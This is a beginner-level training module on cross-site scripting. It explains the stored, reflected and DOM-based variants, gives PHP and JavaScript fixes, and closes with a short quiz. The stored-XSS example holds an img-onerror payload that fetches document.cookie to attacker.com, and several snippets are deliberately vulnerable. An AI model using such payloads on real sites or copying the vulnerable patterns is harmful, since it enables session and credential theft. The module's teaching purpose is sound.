# Module 2: XSS (Cross-Site Scripting)

## 🎯 What is XSS?

Cross-Site Scripting (XSS) is an attack where an attacker injects malicious JavaScript code into a web page, which then:
- Steals user cookies & session tokens
- Steals passwords
- Redirects users to malicious sites
- Performs actions on behalf of the user
- Defaces the website

## 🔴 Three Types of XSS

### 1️⃣ Stored XSS (Most Dangerous)

**What happens:**
1. Attacker injects malicious code into the database (via comments, posts, etc.)
2. When other users view the page, the malicious code executes
3. ALL users are affected

**Example:**
```html
<!-- User submits this comment -->
<img src=x onerror="fetch('http://attacker.com/steal?cookie=' + document.cookie)">

<!-- When other users view this comment, their cookies are sent to attacker! -->
```

### 2️⃣ Reflected XSS

**What happens:**
1. Attacker crafts a malicious URL with code in the query string
2. Attacker tricks user into clicking the link
3. The malicious code executes in that user's browser
4. Only the victim is affected

**Example:**
```
Normal URL:
http://example.com/search?q=laptop

Malicious URL:
http://example.com/search?q=<script>alert('Hacked!')</script>

When victim clicks, the JavaScript runs!
```

### 3️⃣ DOM-based XSS

**What happens:**
1. Vulnerability is in the client-side JavaScript code
2. JavaScript reads user input and writes it directly to the page
3. Malicious code executes

**Example:**
```html
<!-- Vulnerable JavaScript -->
<script>
var userInput = document.location.hash.substring(1);
document.getElementById('output').innerHTML = userInput; // DANGEROUS!
</script>

<!-- If URL is: #<img src=x onerror="alert('XSS')">
     The script will be executed! -->
```

## 🔴 Real-World Vulnerable Code

### ❌ Vulnerable PHP (Reflected XSS)

```php
<?php
// ❌ VULNERABLE - User input directly in HTML
$search = $_GET['q'];
echo "<h1>Search results for: " . $search . "</h1>";
// If someone visits: ?q=<script>alert('Hacked')</script>
// The JavaScript will execute!
?>
```

### ❌ Vulnerable JavaScript (DOM XSS)

```javascript
// ❌ VULNERABLE - innerHTML allows script execution
var userComment = getUserInput();
document.getElementById('comments').innerHTML = userComment;

// If userComment = "<img src=x onerror='alert(\"XSS\")'>"
// The script will execute!
```

### ❌ Vulnerable Node.js/Express (Stored XSS)

```javascript
app.post('/comment', (req, res) => {
    // ❌ VULNERABLE - Storing user input directly without sanitization
    const comment = req.body.comment;
    db.comments.insert({ text: comment });
    res.send('Comment saved!');
});

// If comment = "<script>fetch('http://attacker.com/steal');</script>"
// It will be stored and executed when others view it!
```

## 🛡️ How to Prevent XSS

### ✅ Solution 1: HTML Escape / Encode Output

**PHP - htmlspecialchars():**
```php
<?php
// ✅ SECURE
$search = $_GET['q'];
echo "<h1>Search results for: " . htmlspecialchars($search, ENT_QUOTES, 'UTF-8') . "</h1>";

// Now if someone inputs: <script>alert('XSS')</script>
// It displays as text, NOT as code:
// <h1>Search results for: &lt;script&gt;alert('XSS')&lt;/script&gt;</h1>
?>
```

### ✅ Solution 2: Use textContent Instead of innerHTML

**JavaScript:**
```javascript
// ❌ VULNERABLE
var userInput = getUserInput();
document.getElementById('output').innerHTML = userInput;

// ✅ SECURE
document.getElementById('output').textContent = userInput;
// textContent treats everything as plain text, not HTML
```

### ✅ Solution 3: Use a Templating Engine with Auto-Escaping

**Node.js with EJS:**
```ejs
<!-- ✅ SECURE - Auto-escapes by default -->
<p><%= userComment %></p>

<!-- NOT escaped (use only for trusted content): -->
<p><%- trustedHTML %></p>
```

### ✅ Solution 4: Content Security Policy (CSP)

**Add to HTTP headers:**
```
Content-Security-Policy: script-src 'self'; object-src 'none';
```

This tells the browser:
- Only execute scripts from YOUR domain (`'self'`)
- Block inline scripts
- Block all plugins

### ✅ Solution 5: Input Validation

```javascript
// Validate user input
function isValidComment(comment) {
    // Only allow alphanumeric, spaces, and basic punctuation
    return /^[a-zA-Z0-9\s.,!?'-]*$/.test(comment);
}

if (!isValidComment(userInput)) {
    console.error('Invalid input');
}
```

## 🎓 Key Takeaways

| Defense Method | Best For | Strength |
|---|---|---|
| **HTML Escaping** | Output encoding | Very Strong |
| **textContent** | JavaScript | Very Strong |
| **CSP Headers** | Overall protection | Very Strong |
| **Input Validation** | Preventing bad data | Medium |
| **Template Engines** | Web frameworks | Very Strong |

## 🎯 XSS vs SQL Injection Comparison

| Aspect | SQL Injection | XSS |
|--------|---|---|
| **Target** | Database | User's browser |
| **Attack Vector** | SQL queries | JavaScript code |
| **Data at Risk** | Database records | Cookies, session, sensitive data |
| **Prevention** | Prepared statements | HTML escaping, CSP |

## 🔗 Resources

- [OWASP XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [PortSwigger XSS Tutorial](https://portswigger.net/web-security/cross-site-scripting)
- [CWE-79: Improper Neutralization of Input During Web Page Generation](https://cwe.mitre.org/data/definitions/79.html)

## ✅ Quiz Time!

**Q1: Which type of XSS affects multiple users?**
- A) Reflected XSS
- B) Stored XSS
- C) DOM-based XSS

**Answer:** B) Stored XSS (malicious code is saved in database)

**Q2: What's the best way to prevent XSS in JavaScript?**
- A) Use innerHTML with input validation
- B) Use textContent
- C) Allow all HTML but escape tags

**Answer:** B) Use textContent (treats everything as plain text)

---

**Next:** [Module 3: Defense & Prevention](./03-defense.md)
